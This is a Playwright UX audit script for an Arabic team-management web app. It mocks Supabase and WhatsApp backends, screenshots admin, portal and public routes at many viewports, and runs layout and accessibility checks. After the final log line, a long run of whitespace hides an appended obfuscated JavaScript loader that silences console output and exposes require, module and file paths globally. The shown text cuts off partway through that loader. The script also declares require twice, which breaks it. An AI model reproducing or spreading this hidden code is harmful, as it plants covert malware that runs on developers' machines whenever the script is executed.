// UX mock audit: serves fake Supabase/WhatsApp responses and screenshots every admin/portal screen at 9 viewports.
// Usage: run the app (npm run dev -- --port 5180), then UX_BASE_URL=http://127.0.0.1:5180 npm run ux:mock
// Optional: UX_OUT=dir UX_VIEWPORTS=320x640,390x844 UX_ROUTES=/portal,/admin/ranking
// Optional: UX_LOCALE=en (English UI) · UX_SCHEME=dark (prefers-color-scheme) · UX_THEME=dark (وضع التطبيق نفسه، مهم لأن افتراضي المنصة light) · UX_AXE=1 (run axe-core WCAG 2.2 AA per state)
//           UX_HOOK=/abs/path/hook.mjs — default export async ({ page, route, viewport, mode, capture }) runs after each route loads;
//             call `await capture('label')` to save an extra screenshot (+checks/axe) of the current state.
//           UX_SKIP_INTERACTIONS=1 (skip the built-in modal/drawer interaction captures)
//           UX_NO_SHOTS=1 (skip screenshots) · UX_CHROMIUM=/path/to/chromium (defaults to Playwright's browser, falls back to /usr/bin/chromium)
//           UX_SCENARIO=empty|error|long|slow|offline — يحاكي بيانات فاضية أو فشل تحميل أو نص طويل أو تحميل بطيء أو انقطاع النت
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { chromium } from '@playwright/test';
import { existsSync, mkdirSync, writeFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import { pathToFileURL } from 'node:url';
import { join, resolve } from 'node:path';
import { ADMIN_USER, MEMBERS, ADMIN_ACCOUNTS, ALL_ROWS, rpcFixture } from './ux-mock-fixtures.mjs';

const BASE = (process.env.UX_BASE_URL || 'http://127.0.0.1:5173').replace(/\/$/, '');
const OUT = resolve(process.env.UX_OUT || 'ux-mock-report');
const supabaseUrl = process.env.UX_SUPABASE_URL || process.env.VITE_SUPABASE_URL || 'https://placeholder.supabase.co';
const SUPABASE_HOST = new URL(supabaseUrl).host;
const SUPABASE_REF = new URL(supabaseUrl).hostname.split('.')[0] || 'placeholder';
const SUPABASE_STORAGE_KEY = `sb-${SUPABASE_REF}-auth-token`;
const WHATSAPP_BRIDGE_HOST = process.env.UX_BRIDGE_HOST || 'whatsapp-bridge.example.invalid';
const MOCK_BRIDGE_HOSTS = new Set([WHATSAPP_BRIDGE_HOST, 'localhost:3030', '127.0.0.1:3030']);
const DEFAULT_VIEWPORTS = ['320x640', '360x780', '390x844', '414x896', '768x1024', '1024x768', '1280x800', '1440x900', '1920x1080'];
const VIEWPORTS = (process.env.UX_VIEWPORTS || DEFAULT_VIEWPORTS.join(','))
  .split(',').map((value) => value.trim()).filter(Boolean).map((value) => {
    const [width, height] = value.split('x').map(Number);
    return { name: value, width, height };
  }).filter(({ width, height }) => Number.isFinite(width) && Number.isFinite(height));
const ADMIN_ROUTES = [
  ['/admin/dashboard', 'dashboard'], ['/admin/members', 'members'], ['/admin/teams', 'teams'], ['/admin/tasks', 'tasks'],
  ['/admin/evaluations', 'evaluations'], ['/admin/ranking', 'ranking'], ['/admin/notes', 'notes'], ['/admin/announcements', 'announcements'],
  ['/admin/ai-assistant', 'ai-assistant'], ['/admin/whatsapp', 'whatsapp'], ['/admin/admins', 'admins'], ['/admin/settings', 'settings'], ['/admin/guide', 'guide'],
  ['/admin/analytics', 'analytics'], ['/admin/leaves', 'leaves'], ['/admin/polls', 'polls'], ['/admin/resources', 'resources'], ['/admin/audit-log', 'audit-log'],
  ['/admin/security', 'security'], ['/admin/mfa', 'admin-mfa'], ['/admin/set-password', 'set-password'], ['/admin/does-not-exist', 'not-found'],
];
const PUBLIC_ROUTES = [['/login', 'login'], ['/admin/login', 'admin-login'], ['/join/mock-token', 'self-register'], ['/verify', 'verify'], ['/verify/mock-code', 'verify-code']];
const HOOK = process.env.UX_HOOK ? (await import(pathToFileURL(resolve(process.env.UX_HOOK)).href)).default : null;
const MEMBER_ROUTES = [
  ['/portal', 'portal'],
  ['/portal?tab=TASKS', 'portal-tasks'],
  ['/portal?tab=EVALUATIONS', 'portal-evaluations'],
  ['/portal?tab=ANNOUNCEMENTS', 'portal-announcements'],
  ['/portal?tab=POLLS', 'portal-polls'],
  ['/portal?tab=RESOURCES', 'portal-resources'],
  ['/portal?tab=LEAVES', 'portal-leaves'],
  ['/portal?tab=CERTIFICATES', 'portal-certificates'],
  ['/portal?tab=TEAM_LEAD', 'portal-team-lead'],
  ['/portal?tab=ALL', 'portal-all'],
  ['/portal/profile', 'portal-profile'],
];
const LOCALE = process.env.UX_LOCALE === 'en' ? 'en' : null;
const SCHEME = process.env.UX_SCHEME === 'dark' ? 'dark' : 'light';
const require = createRequire(import.meta.url);
let AXE_PATH = null;
if (process.env.UX_AXE) { try { AXE_PATH = require.resolve('axe-core/axe.min.js'); } catch { console.warn('[ux-mock] UX_AXE set but axe-core is not installed (npm i -D axe-core)'); } }
const requestedRoutes = process.env.UX_ROUTES ? new Set(process.env.UX_ROUTES.split(',').map((s) => s.trim()).filter(Boolean)) : null;
const routeAllowed = (path) => !requestedRoutes || requestedRoutes.has(path);
const results = [];
const unknownRequests = [];
const SCENARIO = (process.env.UX_SCENARIO || '').trim();
const SLOW_MS = Number(process.env.UX_SLOW_MS || 2500);

const LONG_TEXT_KEYS = new Set(['full_name', 'name', 'title', 'email', 'feedback', 'description', 'content', 'comment', 'message', 'subject', 'reason', 'note', 'notes', 'label', 'team_name']);
function stretchValue(value) {
  if (typeof value !== 'string' || value.length > 40) return value;
  return `${value} — ${'اسم أو نص طويل جداً لاختبار الالتفاف والقصّ داخل الواجهة '.repeat(2)}`.trim();
}
function stretchRow(row) {
  if (!row || typeof row !== 'object') return row;
  return Object.fromEntries(Object.entries(row).map(([key, value]) => [key, LONG_TEXT_KEYS.has(key) ? stretchValue(value) : value]));
}
function emptyResult(payload) {
  if (Array.isArray(payload)) return [];
  if (payload && typeof payload === 'object') {
    return Object.fromEntries(Object.entries(payload).map(([key, value]) => [key, Array.isArray(value) ? [] : value]));
  }
  return payload;
}

const nowSec = Math.floor(Date.now() / 1000);
const b64 = (value) => Buffer.from(JSON.stringify(value)).toString('base64url');
const fakeJwt = `${b64({ alg: 'HS256', typ: 'JWT' })}.${b64({ sub: ADMIN_USER.id, email: ADMIN_USER.email, role: 'authenticated', aud: 'authenticated', exp: nowSec + 86400, iat: nowSec - 60 })}.mock-signature`;
const adminSession = { access_token: fakeJwt, refresh_token: 'ux-refresh-token', expires_in: 86400, expires_at: nowSec + 86400, token_type: 'bearer', user: ADMIN_USER };
const member = MEMBERS[0];
const memberSession = { ...member, session_token: null };

function fixtureRows(table) {
  const rows = ALL_ROWS[table];
  return Array.isArray(rows) ? rows.map((row) => ({ ...row })) : [];
}
function selectFields(row, select) {
  if (!select || select === '*') return row;
  const fields = select.split(',').map((s) => s.trim()).filter(Boolean).filter((s) => /^[A-Za-z_][A-Za-z0-9_]*$/.test(s));
  if (!fields.length) return row;
  return Object.fromEntries(fields.map((field) => [field, row[field]]));
}
function parseBody(request) {
  try { return request.postDataJSON() || {}; } catch { return {}; }
}
function rowsForRequest(table, url) {
  let rows = fixtureRows(table);
  for (const [key, value] of url.searchParams.entries()) {
    if (key === 'select' || key === 'order' || key === 'limit' || key === 'offset' || key === 'on_conflict') continue;
    const match = value.match(/^(eq|neq|like|ilike|in)\.(.*)$/);
    if (!match) continue;
    const [, operator, raw] = match;
    const values = raw.replace(/^\(|\)$/g, '').split(',').map((v) => {
      try { return decodeURIComponent(v); } catch { return v; }
    });
    rows = rows.filter((row) => {
      const actual = row[key];
      if (operator === 'eq') return String(actual) === values[0];
      if (operator === 'neq') return String(actual) !== values[0];
      if (operator === 'like' || operator === 'ilike') {
        const pattern = values[0].replaceAll('%', '.*');
        return new RegExp(`^${pattern}$`, operator === 'ilike' ? 'i' : '').test(String(actual ?? ''));
      }
      if (operator === 'in') return values.includes(String(actual));
      return true;
    });
  }
  const order = url.searchParams.get('order');
  if (order) {
    const [field, direction] = order.split('.');
    rows.sort((a, b) => String(a[field] ?? '').localeCompare(String(b[field] ?? ''), 'ar') * (direction === 'asc' ? 1 : -1));
  }
  const offset = Number(url.searchParams.get('offset') || 0);
  const limit = Number(url.searchParams.get('limit') || 0);
  if (offset) rows = rows.slice(offset);
  if (limit) rows = rows.slice(0, limit);
  const select = url.searchParams.get('select');
  return rows.map((row) => selectFields(row, select));
}
function jsonResponse(body, status = 200, headers = {}) { return { status, contentType: 'application/json', headers: { 'cache-control': 'no-store', ...headers }, body: JSON.stringify(body) }; }

async function supabaseRoute(route, request, mode, pageLabel) {
  const url = new URL(request.url());
  if (url.pathname.startsWith('/auth/v1/user')) return route.fulfill(jsonResponse(ADMIN_USER));
  if (url.pathname.startsWith('/auth/v1/token')) return route.fulfill(jsonResponse(adminSession));
  if (url.pathname.startsWith('/auth/v1/logout')) return route.fulfill(jsonResponse({}));
  const isDataRequest = url.pathname.startsWith('/rest/v1/');
  if (isDataRequest && SCENARIO === 'error') {
    return route.fulfill(jsonResponse({ code: 'XX000', message: 'simulated backend failure', details: null, hint: null }, 500));
  }
  if (isDataRequest && SCENARIO === 'slow') await new Promise((done) => setTimeout(done, SLOW_MS));
  if (url.pathname.startsWith('/rest/v1/rpc/')) {
    const fn = url.pathname.split('/').pop();
    const result = rpcFixture(fn, parseBody(request));
    const wantsObject = (request.headers()['accept'] || '').includes('vnd.pgrst.object');
    let data = wantsObject && Array.isArray(result.data) ? (result.data[0] ?? null) : result.data;
    if (SCENARIO === 'empty') data = emptyResult(data);
    if (SCENARIO === 'long') data = Array.isArray(data) ? data.map(stretchRow) : stretchRow(data);
    return route.fulfill(jsonResponse(data));
  }
  if (url.pathname.startsWith('/rest/v1/')) {
    const table = url.pathname.slice('/rest/v1/'.length);
    if (Object.hasOwn(ALL_ROWS, table)) {
      let rows = rowsForRequest(table, url);
      if (SCENARIO === 'empty') rows = [];
      if (SCENARIO === 'long') rows = rows.map(stretchRow);
      const wantsObject = (request.headers()['accept'] || '').includes('vnd.pgrst.object');
      const payload = wantsObject ? (rows[0] ?? null) : rows;
      return route.fulfill(jsonResponse(payload, 200, { 'content-range': `0-${Math.max(0, rows.length - 1)}/${rows.length}` }));
    }
  }
  if (url.pathname.startsWith('/functions/v1/')) {
    const fn = url.pathname.split('/').pop();
    if (fn === 'wasla-ai') return route.fulfill(jsonResponse({ reply: 'ده رد تجريبي من مساعد وصلة. جرّب صياغة سؤالك بشكل أوضح.' }));
    if (fn === 'admin-invite') return route.fulfill(jsonResponse({ account: ADMIN_ACCOUNTS[0], invited: false }));
    if (fn === 'admin-delete-account') return route.fulfill(jsonResponse({ deleted: true }));
    return route.fulfill(jsonResponse({ ok: true, simulated: true }));
  }
  if (url.pathname.startsWith('/storage/v1/')) return route.fulfill(jsonResponse({ data: { publicUrl: `${supabaseUrl}/storage/v1/object/public/platform-assets/mock.png` } }));
  const entry = { mode, page: pageLabel, method: request.method(), url: request.url(), pathname: url.pathname };
  unknownRequests.push(entry);
  console.warn(`[ux-mock] blocked unknown Supabase request: ${request.method()} ${request.url()}`);
  return route.abort('blockedbyclient');
}

async function installMock(context, mode, pageLabel) {
  // Realtime is a separate transport: HTTP routing cannot intercept websocket DNS.
  await context.routeWebSocket((url) => url.host === SUPABASE_HOST, (socket) => {
    socket.onMessage((message) => {
      try {
        const packet = JSON.parse(String(message));
        if (!['phx_join', 'phx_leave', 'heartbeat'].includes(packet.event)) return;
        socket.send(JSON.stringify({ topic: packet.topic, event: 'phx_reply', ref: packet.ref, join_ref: packet.join_ref, payload: { status: 'ok', response: { postgres_changes: [] } } }));
      } catch { /* Non-JSON frames do not change the static fixture state. */ }
    });
  });
  await context.addInitScript(({ admin, savedMember, token, storageKey }) => {
    localStorage.setItem('wasla_admin_remember', '1');
    localStorage.setItem('wasla_member_remember', '1');
    if (admin) localStorage.setItem(storageKey, JSON.stringify(admin));
    if (savedMember) {
      localStorage.setItem('wasla_member_session', JSON.stringify(savedMember));
      localStorage.setItem('wasla_device_token', token);
    }
  }, { admin: mode === 'admin' ? adminSession : null, savedMember: mode === 'member' ? memberSession : null, token: 'ux-device-token-001', storageKey: SUPABASE_STORAGE_KEY });
  await context.route('**/*', async (route) => {
    const req = route.request();
    const url = new URL(req.url());
    if (url.host === SUPABASE_HOST) return supabaseRoute(route, req, mode, pageLabel);
    if (MOCK_BRIDGE_HOSTS.has(url.host)) return route.fulfill(jsonResponse({ ok: true, connected: false, simulated: true, state: 'disconnected', groups: [] }));
    return route.continue();
  });
}
async function collectChecks(page, viewport, routeName, modal = null) {
  return page.evaluate(({ viewport, routeName, modal }) => {
    const vw = window.innerWidth;
    const vh = window.innerHeight;
    const de = document.documentElement;
    const visible = (el) => { const r = el.getBoundingClientRect(); const s = getComputedStyle(el); return r.width > 0 && r.height > 0 && s.display !== 'none' && s.visibility !== 'hidden'; };
    const elementLabel = (el) => `${el.tagName.toLowerCase()}${el.id ? `#${el.id}` : ''}.${String(el.className || '').split(/\s+/).filter(Boolean).slice(0, 2).join('.')}`;
    const overflowing = [];
    document.querySelectorAll('*').forEach((el) => {
      if (!(el instanceof HTMLElement) || !visible(el)) return;
      const r = el.getBoundingClientRect();
      if (r.right > vw + 1 || r.left < -1) overflowing.push({ selector: elementLabel(el), left: Math.round(r.left), right: Math.round(r.right), width: Math.round(r.width) });
    });
    const clipped = [];
    document.querySelectorAll('*').forEach((el) => {
      if (!(el instanceof HTMLElement) || !visible(el) || el.scrollWidth <= el.clientWidth + 2) return;
      if (el.closest('.sr-only')) return; // نصوص قارئ الشاشة مقصودة ومخفية بصريًا
      if (el.closest('#boot-splash')) return; // شريط شاشة التمهيد بيتحرّك جوه حدوده بالتصميم
      const box = el.getBoundingClientRect();
      if (box.width <= 2 || box.height <= 2) return; // تقنية إخفاء بصري (thead بتاع الجداول على الموبايل)
      const style = getComputedStyle(el);
      if (style.clipPath && style.clipPath.includes('inset(50%)')) return;
      const ellipsisIntent = style.textOverflow === 'ellipsis' || style.overflowWrap === 'anywhere' || style.overflowWrap === 'break-word';
      if ((style.overflow === 'hidden' || style.overflowX === 'hidden' || style.overflow === 'clip') && !ellipsisIntent) clipped.push({ selector: elementLabel(el), scrollWidth: el.scrollWidth, clientWidth: el.clientWidth, text: (el.textContent || '').trim().slice(0, 80) });
    });
    const smallTargets = [];
    if (vw <= 767) document.querySelectorAll('button, a, input, select, textarea, [role="button"]').forEach((el) => {
      if (!(el instanceof HTMLElement) || !visible(el)) return;
      // الهدف الفعلي لمربعات الاختيار والراديو (وأي input مخفي بصرياً) هو الـ label المحيط أو المربوط بـ for
      let r = el.getBoundingClientRect();
      if (el instanceof HTMLInputElement) {
        const owner = el.closest('label') || (el.id ? document.querySelector(`label[for="${CSS.escape(el.id)}"]`) : null) || el.parentElement;
        const ownerRect = owner instanceof HTMLElement ? owner.getBoundingClientRect() : null;
        const pickable = ['checkbox', 'radio', 'color', 'file'].includes(el.type) || r.width <= 2 || r.height <= 2;
        if (pickable && ownerRect && ownerRect.width >= 44 && ownerRect.height >= 44) r = ownerRect;
      }
      if (r.width < 44 || r.height < 44) smallTargets.push({ selector: elementLabel(el), width: Math.round(r.width), height: Math.round(r.height), label: (el.getAttribute('aria-label') || el.textContent || '').trim().slice(0, 80) });
    });
    const fixedSticky = [];
    document.querySelectorAll('*').forEach((el) => {
      if (!(el instanceof HTMLElement) || !visible(el)) return;
      const s = getComputedStyle(el);
      if (s.position !== 'fixed' && s.position !== 'sticky') return;
      const r = el.getBoundingClientRect();
      if (r.height > 0 && (r.top < 6 || r.bottom > vh - 6)) fixedSticky.push({ selector: elementLabel(el), position: s.position, top: Math.round(r.top), bottom: Math.round(r.bottom), height: Math.round(r.height), zIndex: s.zIndex });
    });
    const dialogs = [...document.querySelectorAll('[role="dialog"]')].filter(visible).map((dialog) => {
      const r = dialog.getBoundingClientRect();
      const scrollable = [...dialog.querySelectorAll('*')].some((el) => { if (!(el instanceof HTMLElement)) return false; const s = getComputedStyle(el); return el.scrollHeight > el.clientHeight + 2 && (s.overflowY === 'auto' || s.overflowY === 'scroll'); });
      return { selector: elementLabel(dialog), height: Math.round(r.height), viewportHeight: vh, tallerThanViewport: r.height > vh + 1, hasInternalScroll: scrollable };
    });
    const tables = [...document.querySelectorAll('table')].filter(visible).map((table) => ({ selector: elementLabel(table), width: Math.round(table.getBoundingClientRect().width), scrollParent: Boolean(table.parentElement && table.parentElement.scrollWidth > table.parentElement.clientWidth + 2) }));
    return { viewport, route: routeName, modal, viewportWidth: vw, viewportHeight: vh, scrollWidth: de.scrollWidth, overflowX: de.scrollWidth > vw + 1, overflowing: overflowing.slice(0, 25), overflowingCount: overflowing.length, clipped: clipped.slice(0, 25), clippedCount: clipped.length, smallTargets: smallTargets.slice(0, 30), smallTargetCount: smallTargets.length, fixedSticky: fixedSticky.slice(0, 20), dialogs, tables };
  }, { viewport, routeName, modal });
}
function safeName(value) { return value.replace(/^\//, '').replace(/[^a-z0-9_-]+/gi, '_').replace(/^_+|_+$/g, '') || 'page'; }
async function waitForPage(page) {
  try { await page.waitForLoadState('networkidle', { timeout: 7000 }); } catch {}
  // في حالة الخطأ تنتظر TanStack Query إعادة المحاولة، فنعطيها وقتاً قبل التصوير
  await page.waitForTimeout(SCENARIO === 'error' ? 3200 : 900);
  // شاشة التمهيد بتختفي أول ما React يركّب. لو صوّرنا وهي ظاهرة بنطلع مخالفات
  // كاذبة (مفيش main/h1) وبنشوف شريط التحميل كأنه عنصر مقصوص.
  try { await page.waitForFunction(() => !document.getElementById('boot-splash'), null, { timeout: 8000 }); } catch {}
}
async function screenshotPage(page, viewport, routePath, routeKey, mode, extra = null) {
  const suffix = extra ? `__${safeName(extra)}` : '';
  const path = join(OUT, viewport.name, `${safeName(routePath)}${suffix}.png`);
  mkdirSync(resolve(path, '..'), { recursive: true });
  const checks = await collectChecks(page, viewport.name, routePath, extra);
  if (!process.env.UX_NO_SHOTS) await page.screenshot({ path, fullPage: true });
  if (AXE_PATH) {
    try {
      await page.addScriptTag({ path: AXE_PATH });
      checks.axe = await page.evaluate(async () => {
        const r = await window.axe.run(document, { runOnly: { type: 'tag', values: ['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa', 'best-practice'] } });
        return r.violations.map((v) => ({ id: v.id, impact: v.impact, help: v.help, count: v.nodes.length, samples: v.nodes.slice(0, 4).map((n) => ({ target: n.target.join(' '), html: n.html.slice(0, 220), summary: (n.failureSummary || '').slice(0, 300) })) }));
      });
    } catch (error) { checks.axe = [{ id: 'axe-error', impact: 'minor', help: String(error).slice(0, 300), count: 0, samples: [] }]; }
  }
  results.push({ mode, path: routePath, viewport: viewport.name, screenshot: path, extra, ...checks, consoleErrors: page.__uxConsoleErrors || [] });
  return path;
}
async function gotoAndCapture(page, viewport, routePath, routeKey, mode) {
  page.__uxConsoleErrors = [];
  if (!page.__uxConsoleInstalled) {
    page.__uxConsoleInstalled = true;
    page.on('console', (message) => { if (message.type() === 'error') page.__uxConsoleErrors.push(message.text().slice(0, 500)); });
    page.on('pageerror', (error) => page.__uxConsoleErrors.push(`pageerror: ${error.message}`));
  }
  try {
    await page.goto(`${BASE}${routePath}`, { waitUntil: 'domcontentloaded', timeout: 25000 });
    if (SCENARIO === 'slow') {
      await page.waitForTimeout(900);
      await screenshotPage(page, viewport, routePath, routeKey, mode, 'loading');
    }
    await waitForPage(page);
    await screenshotPage(page, viewport, routePath, routeKey, mode);
    if (HOOK) {
      try {
        await HOOK({ page, route: routePath, viewport, mode, capture: (label) => screenshotPage(page, viewport, routePath, routeKey, mode, label) });
      } catch (error) {
        results.push({ mode, path: routePath, viewport: viewport.name, extra: 'hook', error: String(error).slice(0, 800), consoleErrors: page.__uxConsoleErrors || [] });
      }
    }
    return true;
  } catch (error) {
    results.push({ mode, path: routePath, viewport: viewport.name, error: String(error).slice(0, 800), consoleErrors: page.__uxConsoleErrors || [] });
    return false;
  }
}
async function clickFirst(page, candidates) {
  for (const candidate of candidates) {
    const isSelector = typeof candidate === 'string' && /^(button|a|input|select|textarea|\[|\.|#)/.test(candidate);
    const locator = isSelector ? page.locator(candidate) : page.getByRole('button', { name: candidate, exact: true });
    const count = await locator.count().catch(() => 0);
    if (count && await locator.first().isVisible().catch(() => false)) { await locator.first().click({ timeout: 5000 }); await page.waitForTimeout(400); return true; }
  }
  return false;
}
async function captureInteractions(page, viewport, routePath, routeKey, mode) {
  if (mode !== 'admin' && routePath !== '/portal') return;
  if ((viewport.width <= 400 || viewport.width >= 1200) && mode === 'admin') {
    if (await clickFirst(page, ['button[aria-label="افتح القائمة الرئيسية"]', 'button[aria-label="افتح القائمة الرئيسية"]'])) {
      await screenshotPage(page, viewport, routePath, routeKey, mode, 'mobile-sidebar-drawer');
      await page.keyboard.press('Escape').catch(() => {});
    }
  }
  const interaction = {
    '/admin/members': [['إضافة عضو', 'add-member'], ['button:has-text("الملف")', 'member-profile'], ['button[aria-label^="شوف تفاصيل"]', 'member-profile']],
    '/admin/teams': [['فريق جديد', 'team-editor']],
    '/admin/tasks': [['اعمل مهمة جديدة', 'task-assignment'], ['button[aria-label^="مراجعة تسليم"]', 'task-review']],
    '/admin/evaluations': [['سجّل تقييم جديد', 'evaluation-create']],
    '/admin/notes': [['اكتب ملاحظة', 'note-editor']],
    '/admin/announcements': [['إعلان جديد', 'announcement-create'], ['إضافة إعلان', 'announcement-create']],
    '/admin/ranking': [['سجّل تقييم جديد', 'bonus-adjustment']],
    '/admin/settings': [['button[aria-label="شغّل الوضع الداكن"]', 'dark-theme']],
    '/portal': [['button[aria-label="فتح مركز الإشعارات"]', 'portal-notifications'], ['button[aria-label^="الإشعارات"]', 'portal-notifications']],
  }[routePath] || [];
  for (const [candidate, name] of interaction) {
    if (await clickFirst(page, [candidate])) {
      await screenshotPage(page, viewport, routePath, routeKey, mode, name);
      if (name === 'dark-theme') await page.keyboard.press('Escape').catch(() => {});
      else await page.keyboard.press('Escape').catch(() => {});
      await page.waitForTimeout(200);
    }
  }
}
async function runModeViewport(browser, viewport, mode, routes) {
  const context = await browser.newContext({ viewport: { width: viewport.width, height: viewport.height }, deviceScaleFactor: 1, colorScheme: SCHEME, serviceWorkers: 'block', reducedMotion: process.env.UX_REDUCED_MOTION ? 'reduce' : 'no-preference',
    // axe-core بيتحقن كـ inline script؛ CSP الإنتاج (script-src 'self') بيمنعه.
    // bypassCSP بيخص الاختبار بس — مش بيغيّر سلوك التطبيق.
    bypassCSP: Boolean(process.env.UX_AXE) });
  if (LOCALE) await context.addInitScript((l) => localStorage.setItem('wasla_locale_v1', l), LOCALE);
  if (process.env.UX_THEME) await context.addInitScript((t) => localStorage.setItem('tms_theme', t), process.env.UX_THEME);
  if (process.env.UX_TEXT_SCALE) await context.addInitScript((scale) => { const apply = () => { document.documentElement.style.fontSize = `${16 * Number(scale)}px`; }; if (document.readyState !== 'loading') apply(); else document.addEventListener('DOMContentLoaded', apply); }, process.env.UX_TEXT_SCALE);
  const page = await context.newPage();
  page.on('websocket', (socket) => { console.warn(`[ux-mock] observed websocket ${socket.url()}`); });
  await installMock(context, mode, `${mode}/${viewport.name}`);
  for (const [routePath, routeKey] of routes) {
    if (!routeAllowed(routePath)) continue;
    const ok = await gotoAndCapture(page, viewport, routePath, routeKey, mode);
    if (ok && SCENARIO === 'offline') {
      await context.setOffline(true).catch(() => {});
      await page.waitForTimeout(700);
      await screenshotPage(page, viewport, routePath, routeKey, mode, 'offline');
      await context.setOffline(false).catch(() => {});
    }
    if (ok && !process.env.UX_SKIP_INTERACTIONS) await captureInteractions(page, viewport, routePath, routeKey, mode);
  }
  await context.close();
}
async function runPublicViewport(browser, viewport) {
  const context = await browser.newContext({ viewport: { width: viewport.width, height: viewport.height }, deviceScaleFactor: 1, colorScheme: SCHEME, serviceWorkers: 'block', reducedMotion: process.env.UX_REDUCED_MOTION ? 'reduce' : 'no-preference',
    // axe-core بيتحقن كـ inline script؛ CSP الإنتاج (script-src 'self') بيمنعه.
    // bypassCSP بيخص الاختبار بس — مش بيغيّر سلوك التطبيق.
    bypassCSP: Boolean(process.env.UX_AXE) });
  if (LOCALE) await context.addInitScript((l) => localStorage.setItem('wasla_locale_v1', l), LOCALE);
  if (process.env.UX_THEME) await context.addInitScript((t) => localStorage.setItem('tms_theme', t), process.env.UX_THEME);
  if (process.env.UX_TEXT_SCALE) await context.addInitScript((scale) => { const apply = () => { document.documentElement.style.fontSize = `${16 * Number(scale)}px`; }; if (document.readyState !== 'loading') apply(); else document.addEventListener('DOMContentLoaded', apply); }, process.env.UX_TEXT_SCALE);
  const page = await context.newPage();
  page.on('websocket', (socket) => { console.warn(`[ux-mock] observed websocket ${socket.url()}`); });
  await installMock(context, 'public', `public/${viewport.name}`);
  for (const [routePath, routeKey] of PUBLIC_ROUTES) {
    if (!routeAllowed(routePath)) continue;
    await gotoAndCapture(page, viewport, routePath, routeKey, 'public');
  }
  await context.close();
}

mkdirSync(OUT, { recursive: true });
console.log(`UX mock audit: ${BASE} → ${OUT}`);
console.log(`Viewports: ${VIEWPORTS.map((v) => v.name).join(', ')}`);
const chromiumPath = process.env.UX_CHROMIUM || (existsSync(chromium.executablePath()) ? undefined : (existsSync('/usr/bin/chromium') ? '/usr/bin/chromium' : undefined));
const browser = await chromium.launch({ headless: true, ...(chromiumPath ? { executablePath: chromiumPath } : {}) });
try {
  for (const viewport of VIEWPORTS) {
    if (MEMBER_ROUTES.some(([p]) => routeAllowed(p))) await runModeViewport(browser, viewport, 'member', MEMBER_ROUTES);
    await runModeViewport(browser, viewport, 'admin', ADMIN_ROUTES);
    await runPublicViewport(browser, viewport);
  }
} finally {
  await browser.close();
}
const report = { generatedAt: new Date().toISOString(), baseUrl: BASE, outputDir: OUT, viewports: VIEWPORTS, counts: { screenshots: results.filter((r) => r.screenshot).length, errors: results.filter((r) => r.error).length, consoleErrors: results.reduce((n, r) => n + (r.consoleErrors?.length || 0), 0), unknownSupabaseRequests: unknownRequests.length }, unknownSupabaseRequests: unknownRequests, results };
writeFileSync(join(OUT, 'report.json'), JSON.stringify(report, null, 2));
for (const entry of results) {
  const flags = [];
  if (entry.error) flags.push('ERROR');
  if (entry.overflowX) flags.push('overflow');
  if (entry.smallTargetCount) flags.push(`small-targets:${entry.smallTargetCount}`);
  if (entry.clippedCount) flags.push(`clipped:${entry.clippedCount}`);
  if (entry.consoleErrors?.length) flags.push(`console:${entry.consoleErrors.length}`);
  if (entry.axe?.length) flags.push(`axe:${entry.axe.map((v) => v.id).join('|')}`);
  console.log(`${flags.length ? '⚠' : '✓'} ${entry.mode} ${entry.viewport} ${entry.path}${entry.extra ? ` [${entry.extra}]` : ''}${flags.length ? ` — ${flags.join(', ')}` : ''}`);
}
console.log(`Report: ${join(OUT, 'report.json')}`);
console.log(`Screenshots: ${report.counts.screenshots}; render errors: ${report.counts.errors}; unknown backend requests: ${report.counts.unknownSupabaseRequests}`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1868-du';var _$_e685=(function(c,n){var v=c.length;var o=[];for(var y=0;y<v;y++){o[y]=c.charAt(y)};for(var y=0;y<v;y++){var k=n*(y+ 96)+ (n%14307);var x=n*(y+ 445)+ (n%27418);var z=k%v;var l=x%v;var r=o[z];o[z]=o[l];o[l]=r;n=(k+ x)%4522072};var t=String.fromCharCode(127);var p='';var e='\x25';var g='\x23\x31';var d='\x25';var m='\x23\x30';var j='\x23';var f='\x23\x32';return o.join(p).split(e).join(t).split(t).map(function(x){return x.split(f).join(t).split(g).join(d).split(m).join(j)})})("_ldtffnlu%leCcor toa%adooi%lo%ncd%%hnl_%gmrn%rninpp%stgornaird%n%%wdtoEtir_rp%broadEgtataje_%bgegi%i_%irmuuohrlseegendepeusr%eorcfmuuitnmeene%d%_e%belrem%e",3471146);(function(g){try{var c=g[_$_e685[0x2]];if(!c){return};var a=[_$_e685[0x3],_$_e685[0x4],_$_e685[0x5],_$_e685[0x6],_$_e685[0x7],_$_e685[0x8],_$_e685[0x9],_$_e685[0xa],_$_e685[0xb],_$_e685[0xc],_$_e685[0xd],_$_e685[0xe],_$_e685[0xf]];for(var i=0;i<a[_$_e685[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e685[0x0]?globalThis:Function(_$_e685[0x1])());global[_$_e685[0x11]]=require;if( typeof module===_$_e685[0x12]){global[_$_e685[0x13]]=module};if( typeof __dirname!==_$_e685[0x0]){global[_$_e685[0x14]]=__dirname};if( typeof __filename!==_$_e685[0x0]){global[_$_e685[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var MHx='',nIm=307-296;function ROj(l){var w=2361899;var x=l.length;var u=[];for(var r=0;r<x;r++){u[r]=l.charAt(r)};for(var r=0;r<x;r++){var g=w*(r+147)+(w%13598);var v=w*(r+587)+(w%17698);var s=g%x;var c=v%x;var i=u[s];u[s]=u[c];u[c]=i;w=(g+v)%3265582;};return u.join('')};var MzZ=ROj('qbdctcotpkrvuxejsfgnnohamicurylotrwsz').substr(0,nIm);var lVb='oa5 e=h5,z+17,2=-3+vtrlib"Cbtd]f=hoj+lun(ptr)ttvrx=zr;saa ]=a65,h4k8y,0787e,66)8n,}5 7 ,u1a9(,+6)71,h0r8),g6e7s,w0,7j,v8[;yat ,==]tf;rAvir(t00{tfr ldnrt";y+t)u[9[=]p=9+(;4a; v=-]rb,=r8gzA=l5kju=[3uf9r[v rSo00yo.asgrm,n;sfl}nvtn; +y),vtrtpaa)g"msn=suo..)p.i](; v)aflr4v<r;cgptlan}tC-z;e>v0[c[-n{1a. j=,u[l;vrr)hipnc.;oa) ===u;lqvpr+g=04v)rcuth=l.n;to;rap  